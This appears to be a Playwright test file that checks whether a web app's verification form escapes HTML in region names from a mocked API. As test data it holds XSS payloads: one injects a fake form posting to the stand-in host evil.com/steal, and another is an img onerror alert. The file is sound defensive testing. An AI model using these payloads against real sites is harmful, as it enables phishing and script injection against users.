import { test, expect } from '@playwright/test';
import { apiLogin } from './helpers.js';

test.describe('Verification form XSS protection', () => {
    test('region name with HTML payload is escaped and not injected', async ({ page }) => {
        // Mock communities API to return a region with HTML payload
        const maliciousName = '</option></select><form action="https://evil.com/steal">Fake Form</form><select><option>';

        await page.route('**/api/v1/communities', async (route) => {
            await route.fulfill({
                status: 200,
                contentType: 'application/json',
                body: JSON.stringify({
                    regions: [
                        {
                            id: 'region-1',
                            name: maliciousName,
                            type: 'neighborhood',
                        },
                    ],
                }),
            });
        });

        // Login and navigate to verification page
        await apiLogin(page, 'judy@test.com');
        await page.goto('/verify');

        // Wait for the region select to load
        const regionSelect = page.locator('#region_id');
        await expect(regionSelect).toBeVisible();

        // Verify that the injected form does NOT exist in the DOM
        await expect(page.locator('form[action="https://evil.com/steal"]')).toHaveCount(0);

        // Verify that the option text contains the raw malicious string, not interpreted as HTML
        const optionText = await page.locator('#region_id option:nth-child(2)').textContent();
        expect(optionText).toBe(`${maliciousName} (neighborhood)`);

        // Verify the select still has only 2 options (blank + our malicious region)
        const options = await page.locator('#region_id option').count();
        expect(options).toBe(2);
    });

    test('region name with special characters is properly escaped', async ({ page }) => {
        const specialName = 'Test < > & " \'';

        await page.route('**/api/v1/communities', async (route) => {
            await route.fulfill({
                status: 200,
                contentType: 'application/json',
                body: JSON.stringify({
                    regions: [
                        {
                            id: 'region-2',
                            name: specialName,
                            type: 'city',
                        },
                    ],
                }),
            });
        });

        await apiLogin(page, 'judy@test.com');
        await page.goto('/verify');

        await expect(page.locator('#region_id')).toBeVisible();

        const optionText = await page.locator('#region_id option:nth-child(2)').textContent();
        expect(optionText).toBe(`${specialName} (city)`);
    });

    test('no injected elements exist in the form when regions have arbitrary tags', async ({ page }) => {
        const tagPayload = '<img src=x onerror=alert("xss")>';
        let consoleMessageFired = false;

        // Set up page dialog handler before navigation
        page.on('dialog', () => {
            consoleMessageFired = true;
        });

        await page.route('**/api/v1/communities', async (route) => {
            await route.fulfill({
                status: 200,
                contentType: 'application/json',
                body: JSON.stringify({
                    regions: [
                        {
                            id: 'region-3',
                            name: tagPayload,
                            type: 'city_block',
                        },
                    ],
                }),
            });
        });

        await apiLogin(page, 'judy@test.com');
        await page.goto('/verify');

        await expect(page.locator('#region_id')).toBeVisible();

        // Verify no images were injected
        await expect(page.locator('img[src="x"]')).toHaveCount(0);

        // Verify no alert was triggered
        expect(consoleMessageFired).toBe(false);

        // Verify the option text contains the raw payload
        const optionText = await page.locator('#region_id option:nth-child(2)').textContent();
        expect(optionText).toContain(tagPayload);
    });
});
